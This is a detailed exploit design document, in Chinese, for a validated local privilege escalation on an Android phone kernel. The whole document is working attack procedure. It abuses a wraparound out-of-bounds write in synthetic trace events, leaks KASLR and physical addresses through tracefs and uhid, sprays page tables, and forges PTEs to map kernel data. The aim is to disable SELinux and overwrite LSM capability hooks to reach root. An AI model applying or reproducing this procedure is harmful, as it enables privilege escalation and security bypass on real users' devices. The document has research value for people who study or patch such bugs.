# UNNUM-769c88155844 合成事件 long[] 确定性越界写 —— LPE 设计（PYB110 / 6.18.21）

- 日期：2026-12-29
- 设备：OnePlus 16（PYB110），Android 17，`6.18.21-android17-5-g5489049a8442-ab16881216-4k`
- 验证 boot：`b35a0e94-70a5-4cdd-b250-c0ef139483a3`（slide `0x24bf000000`）与
  `589f8b9b-fc7f-4b58-a4cd-8af4accf13fe`（slide `0x1b65200000`）；内核物理基址均 `0xc7800000`
- 状态：**已验证**（2026-12-29，工具 v11 全链通过、`fail_count=0`；见 `docs/VALIDATION.zh.md`）
- 前置静态核对：`docs/STATIC_CHECK.zh.md`；事故记录：`docs/INCIDENT.zh.md`
- 原语扩展 P1–P15、LPE 路线 L1–L10 与 KernelSU 加载设计：`docs/LPE_ROUTES_KERNELSU_AND_PRIMITIVES_20261230.zh-CN.md`
- B3 自包含链（无 99163）与 L4 (B3) panic 修复：`docs/VALIDATION.zh.md` §6、`docs/INCIDENT.zh.md` §7

---

## 0. 结论摘要

**原语**：`trace_event_raw_event_synth()` 对 `long[]`（stack 动态字段）用 `len = (u32)(*stack[0] + 1) * 8` 计算预留长度；当 `*stack[0]` 低 32 位取 `0x1fffffff, 0x3fffffff, …, 0xffffffff` 时 `len` 回绕为 0，事件只预留 20 字节（`sizeof(synth_trace_event)=8` + 字段槽 8）；随后 `trace_stack()` 以 `data_offset = struct_size(entry, fields, event->n_u64=1) = 8+8 = 16` 为起点，把 128 字节 `memcpy` 到 `entry+16`（环形偏移 `T+20`，物理 `T+36`），**越过 20 字节事件末尾整整 128 字节**，无竞态、无随机性。

**LPE 路线**（Shell 域，SELinux Enforcing，无开窗）：

1. 把 trace 环形缓冲缩到 2 页/CPU（`buffer_size_kb=7`，0666），释放约 32,888 个 order-0 UNMOVABLE 页；
2. 在同 CPU 上按 2MB 对齐区间做只读缺页喷射，重占为我们的 L3 PTE 页（`GFP_PGTABLE_USER`，UNMOVABLE）；
3. 用 769c 越界写把事件放在 `T=4056`（事件占 ring 4056..4075 = 物理 4072..4091）：128 字节拷贝从物理 4092 开始，**前 4 字节落本页尾 4092..4095（q0 低 32 位，即回绕值），后 124 字节落物理下一页偏移 0..123**，经打包得到 15 个完整 PTE（PTE[0..14]）并把 PTE[15] 置 0；
4. 15 个 PTE 映射内核 `.data` 的 15 个连续物理页（起始 = `pa_base + 0x2991000`），其中 PTE[1] → LSM `static_call` key 页，PTE[10] → `selinux_state` 页，PTE[0] → 零页；
5. 通过用户态映射改写：`capable` 静态调用槽 0/1/2 → `bpf_lsm_capable`、`capset` 槽 0/1 → `bpf_lsm_capset`（同型、过 kCFI），`selinux_state.enforcing=0`；
6. `capset()` 全 caps（`0x1ffffffffff`）→ `setresuid(0,0,0)` → uid=0 + 全 caps；
7. **必须**再用一次 769c 越界写（同一打包方式，PTE[0..14] 全部填零页 special PTE）修复 PTE 页，然后恢复 keys / enforcing / tracefs，进程退出。

**可达性**：Shell（uid 2000，Enforcing）全部前提已实测可达；App Enforcing 不可达（tracefs 被 SELinux 挡）；App+开窗需 53362 + 72402（BPF map value 作受控缓冲）+ 99163。

**主要残余风险**：越界目标物理页若不是我们的 PTE 页（概率低，见 §3.3），124 字节写入可能损坏其他内核页（`panic_on_oops=1`）。缓解：安静 CPU（实测 CPU6/7 背景事件 0/8 条/1.5s）、PTE 喷射前先缩容、`per_cpu/*/stats` 双检查、可选 root 辅助校准。

---

## 1. 原语与触发机制

### 1.1 漏洞代码（设备未修复，fix `769c88155844` 不在设备 ksyms）

`kernel/trace/trace_events_synth.c`：

```c
// trace_event_raw_event_synth() :506, :528-531
unsigned int len;
len = *((unsigned long *)str_val) + 1;   // u64 -> unsigned int 截断
len *= sizeof(unsigned long);            // u32 乘法回绕
fields_size += len;
...
entry = trace_event_buffer_reserve(&fbuffer, trace_file,
                                   sizeof(*entry) + fields_size); // 16 B
...
len = trace_stack(entry, event, stack, data_size, &n_u64);
```

```c
// trace_stack() :467-500
for (len = 0; len < HIST_STACKTRACE_DEPTH /*16*/; len++)
        if (!stack[len]) break;
len *= sizeof(long);                     // 0..128
data_offset = struct_size(entry, fields, event->n_u64) + data_size; // 8 + 8*1 = 16
data_loc = (void *)entry + data_offset;
memcpy(data_loc, stack, len);            // 无边界检查
data->as_dynamic.offset = data_offset;
data->as_dynamic.len = len;
```

回绕条件：`(u32)(low32(stack[0]) + 1) * 8 ≡ 0 (mod 2^32)` ⇔ `low32(stack[0]) ∈ {0x1fffffff, 0x3fffffff, 0x5fffffff, 0x7fffffff, 0x9fffffff, 0xbfffffff, 0xdfffffff, 0xffffffff}`。

### 1.2 事件布局与精确字节账（设备 BTF 核对）

- `struct buffer_data_page`（BTF size=16）：`time_stamp@0`、`commit@8`（`local_t`=`atomic_long_t` 8B）、`data@16`。`BUF_PAGE_HDR_SIZE=16`，`rb_page_capacity=4080`。
- `struct synth_trace_event`：`trace_entry` 8B + `fields[]`（`union trace_synth_field`，每项 8B）。
- 合成事件（1 个 `long[]` 字段）：`n_u64=1`，`fields_size = n_u64*8 + len(0) = 8`，reserve = `sizeof(*entry)+fields_size = 8+8 = 16`。
- `rb_calculate_event_length(16)`：16 ≤ `RB_MAX_SMALL_DATA`(112) → 小事件，`type_len=4`，总长 **20 字节**（4 字节头 + `trace_entry` 8 + 字段槽 8）。
- 设事件起点（环形数据索引，0..4079，对应物理偏移 16+i）为 `T`：
  - 事件头 ring `T..T+3`；entry（`trace_entry` 8B + `fields[0]` 8B）ring `T+4..T+19`；
  - `data_offset = struct_size(entry, fields, 1) + data_size(0) = 8 + 8 = 16`；
  - `data_loc = entry + 16` = ring `T+20` = 物理 `T+36`；
  - `memcpy(128)` 写物理 `T+36 .. T+163`；
  - 预留事件物理 `T+16 .. T+35`（20 字节）；**越界 = 事件末尾之后的全部 128 字节**（`T+36..T+163`）；
  - `memcpy` 后 `trace_stack` 把 `fields[0]` 写为 `offset=16, len=128`（ring `T+12..T+19`，在事件内，与拷贝不重叠）。
- 取 `T=4056`：事件 ring `4056..4075` = 物理 `4072..4091`（`write=4076 ≤ 4080`）；
  - copy 起点物理 `4092`：前 4 字节（q0 低 32 位）落本页尾 `4092..4095`（ring 4076..4079），后 124 字节落**下一页物理 `0..123`**（q0 高 32 位 + q1..q15）；
  - 打包规则（`V[k]` = 目标 PTE[k] 值，`V[15]=0`）：`q0_lo32=0xffffffff`，`q0_hi32=V[0]低32`，`q_k = V[k-1]高32 | (V[k]低32 << 32)`（k=1..14），`q15 = V[14]高32`（高 32 位 0）；
  - 由此得到 15 个完整 PTE（偏移 0..119 = PTE[0..14]）以及 PTE[15] = q15 高 32 位 = 0（非存在，干净）。

### 1.3 触发链（soft 模式 + temp buffer + hist + synth）

1. `synthetic_events` 建合成事件：`cc769 long[] st`（`>>` 追加）。解析后字段类型 `__data_loc long[]`，`is_stack=true, is_dynamic=true, size=8, is_signed=1`。
2. 在 `events/kmem/rss_stat/trigger`（0666）注册 `enable_event:synthetic:cc769`：目标合成事件进入 soft 模式（`ENABLED|SOFT_DISABLED`），rss_stat 获得 `TRIGGER_MODE`。
3. 在 rss_stat 上注册 hist 触发（见 §2.6）：带 `if` 过滤器 → `update_cond_flag` 置 `TRIGGER_COND`；rss_stat 保持 `enable=0`，事件走 `trace_buffered_event` 临时缓冲，`__event_trigger_test_discard` 用临时 entry 调 `event_triggers_call`。
4. 触发链顺序（列表头插，`list_add_rcu`，后加的 hist 在前）：
   - hist 触发器：过滤器匹配（`common_pid==PID && member==1 && size==S`）→ `hist_trigger` → `hist_trigger_elt_update` 计算 var `v = size + CONST` → `resolve_var_refs(self)` → `hist_trigger_actions` → `action_trace` → `trace_synth` → `trace_event_raw_event_synth`；
   - `trace_event_raw_event_synth` 首先 `trace_trigger_soft_disabled(synth_file)`：合成事件在第一次被 `enable_event` 清掉 `SOFT_DISABLED` 之前会直接 return（**首次匹配为 no-op**）；之后合成事件 `ENABLED` 且无 `SOFT_DISABLED`，进入真实环形缓冲（`tracing_on=1` 才 `record_disabled==0`）。
   - `enable_event` 是非 post 触发器（`trigger_enable_cmd` 无 `EVENT_CMD_FL_POST_TRIGGER`），在 `event_triggers_call` 里按列表顺序在 hist 之后执行，清 `SOFT_DISABLED`。
   - 因此：**加 enable_event → 先做一次 rss_stat 预热（tracing_on=0）→ 再加 hist**。预热时 hist 尚未注册，`enable_event` 清掉合成事件 `SOFT_DISABLED`；随后 hist 注册后，每次匹配直接记录真实事件。
5. `v` 的类型/符号性核对（`check_synth_field`）：
   - `v=size+0x<CONST>`：`size` 是 `__field(long, size)`（signed 8B），`parse_expr` 二元 `+` 结果取 operand1 的 `type="long", size=8, is_signed=1`；
   - `hist_field_plus` 为 `u64` 模加（`val1 + val2`）；
   - 合成字段 `__data_loc long[]`：`size=8, is_signed=1, is_stack=true`；`strcmp("__data_loc long[]","long")!=0` 但 `field->size==8 && field->is_signed==1` → 通过。
   - 纯常量 `ptr=0x...`（`u64`, `is_signed=0`）会被拒（这正是 99163 用 `char[]` 而 769c 必须用 `size+CONST` 的原因）。
6. 事件过滤器：`if common_pid == PID && member == 1 && size == 0x<S>`（filter 支持 hex，`kstrtoull(…,0)`；`member` 为 `int`，`MM_ANONPAGES=1`）。

### 1.4 环缓冲写入位置控制

- 复位：`: > trace`（O_TRUNC）→ `tracing_open` → `tracing_reset_online_cpus` → 每 CPU `rb_reset_cpu`：`head_page = list_entry(cpu_buffer->pages)`、`tail_page = commit_page = head_page`、所有页 `write=0, commit=0, entries=0, read=0`、`reader_page` 清空。
- 填充：`trace_marker`（0222）每次 `write()` 产生一个 `ftrace:print` 事件（直接 `__trace_buffer_lock_reserve`，不走 tracepoint）：
  - `size = cnt + sizeof(print_entry)+2 = cnt + 18`；
  - `cnt ≤ 94`：小事件，长度 `ALIGN(cnt+22, 4)`，可达 `{24,28,…,116}`；
  - `cnt ≥ 95`：大事件，长度 `ALIGN(cnt+26, 4)`，可达 `{124,128,…}`（120 不可达）；
  - 时间增量：两次事件间隔 > 2^27 ns（≈134 ms）会加 4 字节 `TIME_EXTEND`；紧循环写无此问题；页首事件（w=0）`delta=0`。
- `T=4056` 的填充：**34 × write(94 字节) + 1 × write(88 字节) = 34×116 + 112 = 4056**（`cnt=88 → size=106 → ALIGN(110,4)=112`，`type_len=27`），恰好停在 4056。
- 事件写入检查：`write = 4056+20 = 4076 ≤ rb_page_capacity(4080)` → 事件留在本页（尾部剩 4 字节未用）；再写任何事件（≥8 字节，实际 ≥24）会 `rb_move_tail` 到下一页 `w=0`（旧页尾 ring 4076..4079 被写 4 字节 padding 头）。
- 单次复位后同一 CPU 的两个环页可各做一次对齐写（命名见 §3.1：复位后首页为 P，`P->next = B`）：
  - 页 P（`cpu_buffer->pages`，复位后首页）：34×116 + 112 → T=4056；
  - 页 B（P 的 list 后继，即缩容前的 tail 页）：P 到 `w=4076`（合成事件后）后再写 35 个 marker：第 1 个（116）触发 `rb_move_tail` 落到 B 的 `w=0..116`，随后 33×116 + 1×112 → B `w=4056`。
- 对齐核验（`per_cpu/cpuX/stats`，0440 root:readtracefs，Shell 在 readtracefs 组可读）：
  - `entries` = `ring_buffer_entries_cpu`，`bytes` = `ring_buffer_bytes_cpu`（= `entries_bytes - read_bytes`，含事件头）；
  - 页 P 轮：填充后 `entries=35, bytes=4056`；合成事件后 `entries=36, bytes=4076`；
  - 页 B 轮：填充后 `entries=71, bytes=8132`（4076+4056）；合成事件后 `entries=72, bytes=8152`；
  - 填充后检查 `bytes==4056 && entries==35`（P 轮）/ `bytes==8132 && entries==71`（B 轮），不满足则不触发、复位重来（防背景事件插入导致偏移）；
  - 触发后检查 `entries/bytes` 是否符合预期；若不符视为可疑（例如中断导致 4 字节 `TIME_EXTEND` 使事件起点变为 4060、拷贝起点变为下一页偏移 0），**先做零页修复轮再重试**（§6.2）。
  - 干扰安全论证（T=4056）：填充期间的干扰会被填充后 stats 检查拦截；stats 采样之后到触发之间的干扰（任何事件 ≥8 字节）使 `w ≥ 4064`，合成事件（20B）放不下 → `rb_move_tail` 到下一页 `w=0`，拷贝落在下一页物理 36..163（页内），不跨页。
- CPU 亲和：`sched_setaffinity` 绑单核（Shell 允许，`Cpus_allowed_list: 0-7`），线程单线程；填充写、rss_stat 缺页、hist 动作、合成事件全部在同一 CPU 的 per-CPU 缓冲上。

---

## 2. 前提与泄漏链（Shell 域，Enforcing）

### 2.1 tracefs 权限（实测）

| 文件 | 权限 | Shell 可用 |
|---|---|---|
| `trace` | 0666 | 读写 ✓（`echo > trace` 复位） |
| `trace_marker` | 0222 | 写 ✓（填充） |
| `tracing_on` | 0666 | 读写 ✓ |
| `synthetic_events` | 0666 | 写 ✓（**只用 `>>`**，红线段规定） |
| `events/kmem/rss_stat/trigger` | 0666 | 写 ✓（hist / enable_event / disable_event） |
| `events/kmem/rss_stat/enable` | 0666 | 写 ✓ |
| `events/kmem/rss_stat/hist` | 0440 root:readtracefs | 读 ✓（Shell 组 3012 readtracefs） |
| `events/kmem/rss_stat/format` | 0440 root:readtracefs | 读 ✓ |
| `buffer_size_kb` | 0666 | 读写 ✓（实测写同值 rc=0） |
| `options/overwrite` | 0666 | 读写 ✓（当前 =1） |
| `per_cpu/cpuX/trace_pipe_raw` | 0440 root:readtracefs | 读 ✓（实测 rc=0） |
| `per_cpu/cpuX/stats` | 0440 root:readtracefs | 读 ✓ |
| `set_event` / `events/enable` / `current_tracer` | 0640 root | **不可写** |
| `error_log` | root | 不可截断（收尾有 root 后截断） |

Shell 身份：`uid=2000 gid=2000 groups=…,3011(uhid),3012(readtracefs) context=u:r:shell:s0`。

### 2.2 受控内核缓冲区：`/dev/uhid` → `uhid->input_buf`

- `/dev/uhid`：`crw-rw---- root:uhid`，Shell 组 3011 可开 ✓。
- `uhid_char_open()`：`kzalloc(sizeof(struct uhid_device)=9232, GFP_KERNEL)`（BTF：size=9232；`input_buf` 偏移 72 = 0x48；`struct uhid_event` size 4380：`type@0` u32、`u@4`）。设备上 9232 > 8KB 走 `__kmalloc_large_noprof`（order-2，`bytes_alloc=16384`），`call_site` = `uhid_char_open+0x2c`（link `0xffffffc080f80390`），对象 16KB 对齐。
- `uhid_char_write(fd, buf, 128)`：`memset(input_buf,0,4380)` → `copy_from_user(input_buf, buf, 128)` → `switch(type)`：`type=0xffffffff` → 默认 `-EOPNOTSUPP`（返回 -95，但 **input_buf 已写入 128 字节**）。
- 载荷布局（input_buf 前 128 字节 = 16 个 qword；打包规则见 §1.2/§4.2）：
  - `q0`（字节 0..7）：低 32 位 = `u32 type = 0xffffffff`（满足回绕），高 32 位 = `V[0]` 低 32 位；
  - `q1..q14`（字节 8..119）：`q_k = V[k-1]高32 | (V[k]低32 << 32)`；
  - `q15`（字节 120..127）：低 32 位 = `V[14]` 高 32 位，高 32 位 = 0（使 PTE[15] = 0）；
  - 全部 16 个 qword 必须非零（`trace_stack` 扫描到 16 个非零 qword 才拷贝 128 字节）。
- 地址泄漏：`kmem:kmalloc` 原始事件
  1. 在 rss_stat/trigger 追加 `enable_event:kmem:kmalloc`（0666）；
  2. 打开 `/dev/uhid`（`uhid_char_open` 的 kmalloc：`bytes_req=9232`，`call_site=uhid_char_open+off`）；
  3. 读 `per_cpu/cpu<c>/trace_pipe_raw`（0440，readtracefs）解析原始 kmalloc 事件：`ptr` 字段（8 字节，trace_entry 偏移 16）即 `uhid_device` 基址 `P`；`input_buf = P + 72`。
     - raw 页格式：前 16 字节为 `buffer_data_page` 头（`time_stamp@0`、`commit@8`），事件从偏移 16 开始；只拷贝 `commit` 字节（commit 之后的内容为 0）；
     - **遗留 filter**：设备上 `events/kmem/kmalloc/filter = comm == "bpfprobe"`（0640 + debugfs_tracing_debug，Shell 不可写）。进程内 `prctl(PR_SET_NAME, "bpfprobe")` 即可匹配；无 filter 的设备直接可用；root 可清空 filter；
     - trace 文本的 `ptr=%p` 会被哈希（kptr_restrict/默认哈希），**必须读 raw**；
     - 读 raw 会轮换 reader_page（reader 页与 head 页互换），因此这一步放在缩容/复位之前；
  4. 清理：`!enable_event:kmem:kmalloc` → `disable_event:kmem:kmalloc` → 触发一次 rss_stat（置目标 SOFT_DISABLED）→ `!disable_event:kmem:kmalloc`（sm_ref 归零且 SOFT_DISABLED=1 → 注销 tracepoint、清 ENABLED）；Stage 1 实测后 `kmalloc/enable` 回到 `0`。
- 备选（App+开窗）：BPF `ARRAY` map `value_size=1024`（`bpf_map_area_alloc(320+1024=1344)` → kmalloc-cg-2k，`map->value = map + 0x140`），用 `BPF_MAP_UPDATE_ELEM` 改内容；地址由 72402 verifier 日志泄漏（§9）。

### 2.3 KASLR slide 泄漏（Shell Enforcing，无 perf）

`uhid_device` 是 direct-map 对象（地址已知），其内 `worker.func` 是文本指针：

- BTF：`struct work_struct`（size=32）：`data@0`、`entry@8`、`func@24`；`uhid_device.worker` 偏移 9200 → **`func` 位于 `P + 9200 + 24 = P + 9224`**。
- `INIT_WORK(&uhid->worker, uhid_device_add_worker)`：`func = uhid_device_add_worker`（link `0xffffffc080f811ec`）。
- 用 99163 字符串读（`synthetic_events` 建 `char[]` 合成事件 + rss_stat hist `ptr=$PTR` + `trace` 文本读取，全部 0666/readtracefs，Shell Enforcing 已实测干净）逐字节读 `P+9224` 的 8 字节 → `func_runtime` → `slide = func_runtime - 0xffffffc080f811ec`。
  - 指针各字节通常非零（本 boot `0xffffffe53ff811ec` → `ec 11 f8 3f e5 ff ff ff`，无 0 字节），一次读即得 8 字节；若遇 0 字节则逐字节读（空串=0）。
  - 备选：perf skid 0211/98937（Shell 域已验证可泄 slide，`exclude_kernel=1` 允许）。

### 2.4 物理基址 `pa_base` 泄漏

- 符号：`kimage_voffset`（link `0xffffffc081a77008`），定义 `kimage_voffset = _text_virtual - _text_physical`（head.S：`adrp x4,_text; sub x4,x4,x0; str x4,kimage_voffset`）。
- 运行时地址 = `0xffffffc081a77008 + slide`；用 99163 逐字节读 8 字节：
  - 本 boot 值 `0xffffffe478000000`（字节 `00 00 00 78 e4 ff ff ff`）：先读 `+3` 得 `78 e4 ff ff ff`（5 字节），再读 `+2` 得空串（=0）→ 补全低 24 位 0；
  - 通用做法：对字节 0..7 逐个读（空串=0），共 ≤8 次；
- `_text_virtual = 0xffffffc080000000 + slide`；`pa_base = _text_virtual - kimage_voffset`。
  - 本 boot：`0xffffffe53f800000 - 0xffffffe478000000 = 0xc7800000` ✓（与 root 读 `/proc/iomem`：Kernel code `0xc7800000–0xc9a0ffff`、Kernel data `0xc9ee0000–0xca1dffff` 一致；`_sdata` offset `0x26e0000` → `0xc9ee0000` ✓）。
- 备选（无 slide/99163 时）：对 2MB 对齐的 RAM 候选做 PTE 暴力枚举（每轮 OOB 写 15 个候选页，签名校验），需硬编码本机 System RAM 区间（本 boot：`c4800000-d77fffff` 含内核镜像，另有 `a6800000-bd3fffff` 等大块；误选非 RAM 会 external abort → 禁止越过已知 RAM 区间）。

### 2.5 背景事件干扰与消除（重要实测）

设备 `set_event` 默认启用 15 个事件（`sde:*` 14 个 + `bpf_trace:bpf_trace_printk`），其中只有 `sde:sde_evtlog`、`sde:tracing_mark_write` 的 `enable` 是 0666，其余 13 个为 0640（Shell 不可写）。

实测（Shell，`tracing_on=1` 1.5 s）：

| CPU | entries | 主要来源 |
|---|---|---|
| 0 | 8645 | `sde_evtlog`、`tracing_mark_write`（crtc_commit/adapter_cb 任务） |
| 1 | 8993 | 同上 |
| 2 | 9214 | 同上 |
| 3 | 810 | 少量 |
| 4 | 1333 | 少量 |
| 5 | 1240 | 少量 |
| 6 | **0** | — |
| 7 | 8 | 偶发任务 |

- 方案 A（首选）：**绑 CPU 6**，临界区（填充+触发）仅数微秒至数十微秒；配合 `stats` 双检查（§1.4）。
- 方案 B（Shell 可做的彻底静默）：对 `set_event` 里每个事件在 `rss_stat/trigger`（0666）追加 `disable_event:<sys>:<evt>`：
  - `event_enable_trigger_parse` 对目标调用 `trace_event_enable_disable(target, 1, 1)`（目标已 ENABLED 时只 `sm_ref++`，不改状态）；
  - 之后任一 rss_stat 事件触发该触发器 → `event_enable_trigger` 置目标 `SOFT_DISABLED` → 目标回调 `trace_trigger_soft_disabled()` 返回 true → 不再记录；
  - 注意：撤销这些 disable_event 触发器时 `sm_ref→0` 且 `SOFT_DISABLED=1` 会**注销**目标事件（清除 ENABLED）；因此收尾必须用 root 把原 `set_event` 列表重新写回（root 可写 `set_event`）。
- 自身事件：rss_stat 是 soft-disabled（临时缓冲，不进环）；合成事件只在 hist 匹配时记录；`trace_marker` 仅我们写。

### 2.6 `size` 的精确预测（每轮）

- `rss_stat` 的 `size = percpu_counter_sum_positive(&mm->rss_stat[member]) << PAGE_SHIFT`（精确求和，非近似）。
- 写缺页（`do_anonymous_page` 写分支）→ `add_mm_counter(mm, MM_ANONPAGES, 1)` → `mm_trace_rss_stat(mm, MM_ANONPAGES)`；**读缺页（零页）不计数**（`setpte` 分支无 `add_mm_counter`）→ 扫描缺页不改变 `size`。
- THP：`/sys/kernel/mm/transparent_hugepage/enabled = [never]` → 无大页，`nr_pages=1`。
- 测量触发器：`hist:keys=size.hex if common_pid == PID && member == 1`（无 action，无 onmatch）；写缺页一次 → 读 `hist` 文件（0440 readtracefs）→ `{ size: <hex> }` → `S_m`；**移除测量触发器**。
- 目标：下一次写缺页 `S_next = S_m + 0x1000`。
- 每轮流程（tracing_on=0 时做测量）：
  1. 删旧 hist；加测量 hist；写缺页 W_m；读 hist 得 `S_m`；删测量 hist；
  2. `CONST = (input_buf_addr - S_next) mod 2^64`（写成 `0x…` 无符号 hex，避免 `-` 被表达式解析当运算符）；
  3. 加攻击 hist：`hist:keys=common_pid:v=size+0x<CONST>:onmatch(kmem.rss_stat).cc769($v) if common_pid == PID && member == 1 && size == 0x<S_next>`；
  4. 复位 → tracing_on=1 → 填充 → stats 检查 → 写缺页 W_e（写新页）→ tracing_on=0 → stats 检查 → 读攻击 hist 确认有本 PID 条目（触发成功）。
- 测量与触发之间不得有本进程的匿名缺页（缓冲、栈预先 touch；`trace_user_fault_read` 用 `__copy_from_user` 会缺页，必须保证 marker 缓冲常驻；`mincore` 预检）。
- 若某次触发未命中过滤器（size 变化），hist 无条目、stats 停在填充值，无 OOB → 安全重试。

---

## 3. 环缓冲页重占（PTE 页）

### 3.1 缩容释放页

- `buffer_size_kb` 写 `7` → `tracing_entries_write` → `ring_buffer_resize(7<<10=7168, RING_BUFFER_ALL_CPUS)`；`nr_pages = DIV_ROUND_UP(7168, 4080) = 2`（最小 2）。
- 缩容前状态：`buffer_size_kb=16387` → 每 CPU 4113 页；8 CPU 共 32,904 页（含 8 个 reader_page）。
- 每 CPU `rb_remove_pages(nr_pages=4111)`：
  - 以 `tail_page` 为起点，摘除其后的 4111 页（`first_page = tail->next … last`），保留 `tail_page`（记 B）与 `next_page`（旧 `tail->prev`，记 P）；
  - 链接关系：`B->next = P`、`P->prev = B`、`P->next = B`（2 页环形）；`cpu_buffer->pages = next_page = P`；
  - `free_buffer_page`：`free_pages(page,0)` + `kfree(buffer_page)`；循环带 `cond_resched`，在对应 CPU 的 `update_pages_work` 上执行 → 释放的 order-0 UNMOVABLE 页进入该 CPU 的 PCP（超出高水位后批量回 buddy）；
  - 保留：每 CPU 2 个 list 页（P、B）+ 1 个 reader 页（不在 list，写路径不可达）。
- 复位（`rb_reset_cpu`）：`head_page = list_entry(cpu_buffer->pages) = P`，`tail_page = commit_page = P`，`rb_head_page_activate` 把 HEAD 标志设在 `P->prev = B` 的 next 链上（即 head = P）。因此**复位后首页是 P，第二页是 B**（写满 P 后 `rb_move_tail` 到 B；再写满 B 时 `rb_is_head_page(P)` 命中 → overwrite 模式 `rb_handle_head_page` 把 head 移到 B，然后从 P 重新开始）。

### 3.2 PTE 喷射

- `mmap(48GB, PROT_READ|WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE)`（`vm.overcommit_memory=1`，VA 39-bit 用户空间 512GB 足够），取 2MB 对齐基址；对每个 2MB 区间 **读** 一次 `region+0x0000`：
  - `do_anonymous_page` 顶部先 `pte_alloc(mm, pmd)` → `pte_alloc_one` → `pagetable_alloc(GFP_PGTABLE_USER = GFP_KERNEL|__GFP_ZERO|__GFP_ACCOUNT, order=0)`（UNMOVABLE，memcg 记账）；
  - 读缺页映射共享零页（`PTE_SPECIAL|is_zero_pfn`），**不分配匿名数据页、不触发 rss_stat**（省一半内存）。
- 数量：`R = 16384`（32GB VA）→ 16384 个 PTE 页（64MB）+ 32 个 PMD 页；可调 16384–24576（48GB，96MB）。
- 绑同 CPU（与环页同 CPU）：`shrink` 后该 CPU 的 PCP 里是其释放的环页，随后该 CPU 上的 PTE 分配优先取 PCP LIFO → 与环页同源。
- 喷射完成后：所有区域的 PTE[0] = 零页 PTE（`PTE_zero`），PTE[1..511]=0。

### 3.3 命中概率与 miss 后果

- 保留页 P/B 的物理邻居：原环页在 boot 时大批量分配（同 migratetype UNMOVABLE），相邻物理页大概率也是环页（已释放）→ 被 PTE 喷射回收的概率 ≈ 喷射数/释放池 ≈ 16384/32888 ≈ 50%（同 CPU PCP 局部性更好）。
- 每 CPU 2 个候选页 × 8 CPU = 16 次机会；只要其中一次邻居是我们的 PTE 页即命中。
- miss 时目标页分类：
  1. **仍是空闲页**（buddy 中）：写脏空闲页内容无影响；`INIT_ON_ALLOC=1` 在下次分配时清零 → 无害；
  2. **其他环页**（其他 CPU 的保留页 / reader 页）：破坏 time_stamp/commit 与数据区前 108 字节（下一页偏移 0..123）；只要不读 trace，随后 `echo > trace` 复位即清（`rb_clear_buffer_page` 置 commit=0/write=0）；reader 页同样被复位清空 → 基本无害；
  3. **我们的 PTE 页**：命中（§4）；
  4. **其他内核页**（slab/页表等）：124 字节攻击者数据 → 很可能 panic。这是残余风险；环页的物理邻居绝大多数是环页（§3.2），且喷射前先缩容、系统静默期操作。
- 不得在 miss 后读取 `trace`/`trace_pipe`/`trace_pipe_raw`（reader 可能解析被破坏的 commit 值）。

### 3.4 命中检测（slide 无关）

- 对每个区域 r 读 `*(u64*)(base_r + 0x1000 + 0x900)`（PTE[1] 映射的 keys 页偏移 0x900 = capable 槽 0）：
  - 非命中区域：page 1 从未缺页 → 读缺页映射零页 → 返回 0（无 rss_stat 计数）；
  - 命中区域：读到 `cap_capable` 运行时指针。
- 签名（与 slide 对齐无关）：读出 7 个槽值并检查"同一 slide"：
  - `s = v_capable0 - 0xffffffc080227b6c`；要求
    - `v_capable1 - s == 0xffffffc08024e554`（safesetid_security_capable）
    - `v_capable2 - s == 0xffffffc0800b4964`（selinux_capable）
    - `v_capable3 - s == 0xffffffc08024d94c`（bpf_lsm_capable）
    - `v_capset0 - s == 0xffffffc08031c5e4`（cap_capset）
    - `v_capset1 - s == 0xffffffc080934150`（selinux_capset）
    - `v_capset2 - s == 0xffffffc0806993b0`（bpf_lsm_capset）
  - 同时要求 `s` 低 21 位 == 0（若 pa_base 2MB 对齐则 slide 亦 2MB 对齐；本机实测成立）且 `s < 0x4000000000`；若低 21 位非 0 则跳过该检查但其余 7 项仍一致即可。
- 读 `base_r + 0x1000 + off` 前，PTE[1] 的 flags 必须可读（USER=1, AP[2]=0 或 RDONLY=0）；PTE[1] 映射的是内核 `.data`（PageReserved 但硬件不看）。

---

## 4. 越界写载荷（PTE 构造）

### 4.1 arm64 PTE 位（设备配置：4K 页、39-bit VA、PA_BITS=48、PGTABLE_LEVELS=3、HW_AFDBM=y、S1PIE 运行时按 ID_AA64MMFR3 启用、POE=y）

- 硬件可写 PTE（EL0 读写，非执行）：
  - `PTE_TYPE_PAGE=0x3`（bits[1:0]）
  - `PTE_ATTRINDX(MT_NORMAL=0)=0`（bits[4:2]）
  - `PTE_USER=1<<6`（AP[1]=1）
  - `PTE_RDONLY=1<<7`（AP[2]=0 → 可写）
  - `PTE_SHARED=3<<8=0x300`
  - `PTE_AF=1<<10=0x400`
  - `PTE_NG=1<<11=0x800`
  - `PTE_DBM/PTE_WRITE=1<<51`（硬件脏位管理；与 AP[2]=0 即"dirty+writable"稳定态）
  - `PTE_PXN=1<<53`、`PTE_UXN=1<<54`
  - 可选 `PTE_DIRTY=1<<55`（软件位）
  - **flags = 0x00e8000000000f43**
  - PIE 索引 = `USER(1)|DBM(2)|PXN(4)|UXN(8) = 0xf` → `PIE_E0[0xf] = PIE_RW_O`（EL0 RW）✓；非 PIE 解释 AP[1]=1/AP[2]=0 → EL0 RW ✓；POIndex=0 → `POR_EL0_INIT` 授予 RWX ✓。
- 零页 special PTE（修复用）：
  - `PTE_SPECIAL=1<<56`、`PTE_RDONLY=1<<7`、无 DBM（PIE 索引 `1|0|4|8 = 0xd` → `PIE_R_O`，只读）、PA = `empty_zero_page`；
  - 内核 `vm_normal_page` 对 special+`is_zero_pfn(pfn)` 返回 NULL（静默，无 bad page map 告警）；
  - **PTE_zero = PA_Z | 0x0160000000000fc3**。

### 4.2 拷贝字节与 PTE 打包（`T=4056`）

拷贝 128 字节从物理 `4092` 开始：`4092..4095`（本页尾 4 字节）= q0 低 32 位（回绕值 `0xffffffff`）；下一页偏移 `0..123` = q0 高 32 位 + q1..q15。下一页偏移 0..119 是 PTE[0..14]，120..127 是 PTE[15]（仅低 32 位被写）。

打包公式（`V[k]` = 目标 PTE[k] 值，`V[15]=0`）：

```
q0  = 0xffffffff | ((V[0]  & 0xffffffff) << 32)
q_k = ((V[k-1] >> 32) & 0xffffffff) | ((V[k] & 0xffffffff) << 32)   k=1..14
q15 = ((V[14] >> 32) & 0xffffffff)                                  // 高 32 位 = 0 → PTE[15]=0
```

| 目标 PTE | VA | 值 `V[k]` | 来源（拷贝字节） |
|---|---|---|---|
| PTE[0] | region+0x0000 | `PTE_zero` | q0 高 32 位 + q1 低 32 位 |
